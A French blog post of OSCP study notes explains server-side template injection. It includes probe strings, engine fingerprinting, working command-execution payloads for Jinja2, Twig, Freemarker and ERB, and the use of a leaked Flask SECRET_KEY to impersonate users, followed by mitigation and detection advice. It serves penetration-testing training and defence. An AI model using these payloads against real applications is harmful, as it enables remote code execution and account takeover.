---
lang: fr
title: "SSTI : quand le modèle se met à calculer"
permalink: /posts/ssti-when-the-template-calculates/
date: 2026-12-27 13:20:00 +0100
categories: [OSCP Notes, Web]
tags: [oscp, web, ssti, jinja2]
description: "Une multiplication prouve la faille, une seconde nomme le moteur. Ensuite, passer du modèle au système."
---

## Quand l'utiliser

Quand votre texte revient dans une page, un courriel ou un PDF **après un traitement** : un nom dans une formule d'accueil, un modèle de message modifiable, une page d'erreur. Si un test de [XSS](/posts/xss-context-first/) marche, essayez aussi celui-ci.

## Commandes rapides

{% raw %}
```text
{{7*7}}
${7*7}
<%= 7*7 %>
#{7*7}
```
{% endraw %}

Si `49` apparaît à la place d'une de ces lignes, le serveur a fait le calcul.

## Comment ça marche

Un moteur de modèles remplace des variables dans un texte. La faille apparaît quand votre texte fait partie du **modèle** au lieu d'être une **valeur** :

```python
render_template_string("Hello " + name)
```

### Nommer le moteur

La syntaxe qui répond élimine la plupart des candidats. Pour les doubles accolades, multipliez un nombre par une **chaîne** : Python répète la chaîne, PHP la convertit.

{% raw %}
| Moteur | Langage | `{{7*'7'}}` | Étape suivante |
|---|---|---|---|
| Jinja2 | Python | `7777777` | `{{config}}` |
| Twig | PHP | `49` | `{{_self}}` |
{% endraw %}

- `${ }` évoque Java (Freemarker, Thymeleaf) ou JavaScript.
- `<%= %>` évoque Ruby (ERB) ou JavaScript (EJS).

Un message d'erreur provoqué par une balise incomplète donne souvent le nom directement.

### Du modèle au système

Jinja2 donne accès aux objets Python, et Python mène au module `os` :

{% raw %}
```text
{{ cycler.__init__.__globals__.os.popen('id').read() }}
```
{% endraw %}

Twig, si la fonction `system` n'est pas désactivée dans PHP :

{% raw %}
```text
{{ ['id']|filter('system') }}
```
{% endraw %}

Freemarker, puis ERB :

```text
${"freemarker.template.utility.Execute"?new()("id")}
<%= `id` %>
```

Ces lignes dépendent de la version et des réglages. Si l'une échoue, regardez ce que le moteur expose plutôt que d'essayer une liste.

### Avant de lancer une commande

Dans Jinja2 avec Flask, `config` montre les réglages de l'application, dont `SECRET_KEY`. Cette clé signe les cookies de session : elle suffit déjà à devenir un autre utilisateur.

## Erreurs fréquentes

- **Confondre avec JavaScript.** Angular et Vue calculent aussi les doubles accolades, dans le **navigateur**. Regardez la réponse avec `curl` : si `49` n'y est pas, ce n'est pas une SSTI.
- **Oublier où le texte s'affiche.** Saisi dans le profil, il peut être calculé dans un courriel.
- **Ne pas encoder.** `#`, `%` et `+` changent de sens dans une adresse.
- **Un outil automatique sans connaître les règles.** Vérifiez ce que votre mission ou votre plateforme autorise.

## Détection et atténuation

- Ne jamais construire un modèle avec le texte d'un utilisateur. Le passer en variable :

{% raw %}
```python
render_template_string("Hello {{ name }}", name=name)
```
{% endraw %}

- Si les utilisateurs doivent écrire des modèles, choisir un moteur sans logique (Mustache), ou un bac à sable tenu à jour, dans un processus isolé.
- Donner à l'application un compte peu privilégié.
- Chercher les doubles accolades, `__globals__` ou `?new()` dans les requêtes, et un shell lancé par l'application.

## Références

- [PortSwigger : server-side template injection](https://portswigger.net/web-security/server-side-template-injection)
- [Jinja : bac à sable](https://jinja.palletsprojects.com/en/stable/sandbox/)
- [CWE-1336](https://cwe.mitre.org/data/definitions/1336.html)
